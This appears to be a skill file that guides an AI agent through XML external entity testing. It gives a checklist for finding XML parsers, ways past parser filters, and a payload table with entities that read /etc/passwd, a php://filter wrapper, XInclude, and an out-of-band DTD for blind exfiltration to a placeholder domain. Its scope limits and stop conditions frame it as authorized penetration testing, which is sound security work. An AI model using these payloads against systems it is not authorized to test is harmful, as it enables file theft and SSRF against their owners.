---
name: web-xxe
description: "Invoke this skill when an endpoint parses XML: in-band and blind external entities, parameter entities, file disclosure, SSRF through the parser, OOB exfiltration, and parser quirks in SOAP, SAML, SVG, Office and RSS inputs."
phase: [vuln, exploit]
keywords: [xxe, xml external entity, oob, doctype]

---

# XML External Entities

Any XML parser that resolves external entities is a file-read and SSRF primitive. The important distinction is in-band (the entity value is echoed) versus blind (only side channels return data).

Attribution: condensed and rewritten from `SnailSploit/Claude-Red` `Skills/web/offensive-xxe` (MIT).

## Boundaries

- File reads target harmless files (`/etc/hostname`, `win.ini`, the app's own config path) before anything sensitive.
- Billion-laughs and other entity-expansion DoS is out of scope; it degrades the service for other users.
- Blinded exfiltration goes to OAST_DOMAIN you control.

## Checklist

### 1. Find XML parsers

- Content-Type `application/xml`, `text/xml`, `application/soap+xml`; endpoints that accept both JSON and XML.
- File uploads that are parsed: SVG, DOCX/XLSX (zip + XML), RSS/OPML import.
- SAML assertions, SOAP actions, XHTML in mail templates, configuration import.
- JSON endpoints that accept an XML body when the `Content-Type` is changed.

### 2. In-band probe

- Inject a DOCTYPE with an internal entity and reference it in a field that is echoed back:
  `<!DOCTYPE x [<!ENTITY t "MARKER">]>` then `<x>&t;</x>`.
- Then a file entity: `<!ENTITY t SYSTEM "file:///etc/hostname">`.
- Watch for the value appearing in the response, an error message, or a generated document.

### 3. Blind and OOB

- Parameter entities for out-of-band: define `% remote; %int; %t;%` with a DTD hosted on OAST_DOMAIN.
- Exfiltrate a file by putting its content into a URL path: error-based (`file:///nonexistent/CONTENT`) or a DTD that concatenates into a request.
- Check for FTP/SMB egress paths when HTTP is blocked.

### 4. Bypass parser restrictions

- `SYSTEM` versus `PUBLIC` identifiers, `php://filter` wrappers for base64 output.
- UTF-16 encoded documents, BOM variations, nested entities to defeat naive string checks.
- XInclude (`<xi:include href="file:///etc/passwd">`) when DOCTYPE is stripped.
- SVG: external entity inside `<!DOCTYPE svg>`, or `<image href="file:///...">` in a renderer.

### 5. Confirm impact

- A config file that contains credentials or an internal URL.
- SSRF to an internal service through the parser (see web-ssrf for impact framing).
- For SAML: signature wrapping or entity expansion reaching assertion parsing.

## Reference

| Goal | Payload |
|---|---|
| Echo test | `<!DOCTYPE x [<!ENTITY t "MARKER">]><x>&t;</x>` |
| File read | `<!ENTITY t SYSTEM "file:///etc/passwd">` |
| PHP base64 | `<!ENTITY t SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">` |
| OOB DTD | `<!ENTITY % r SYSTEM "http://OAST_DOMAIN/x.dtd">%r;` |
| XInclude | `<xi:include href="file:///etc/passwd"/>` |

## Evidence gate

- The request with the DOCTYPE, the response (or OAST hit) carrying the file content.
- For blind: the DTD used and the exfiltrated value captured at your listener.
- State which parser processed it (SOAP stack, SAML library, image renderer).

## Stop conditions

- DOCTYPE is stripped but XInclude works: report the narrower primitive and stop.
- No echo, no OOB egress, no error text: record the parser as non-vulnerable to entities.
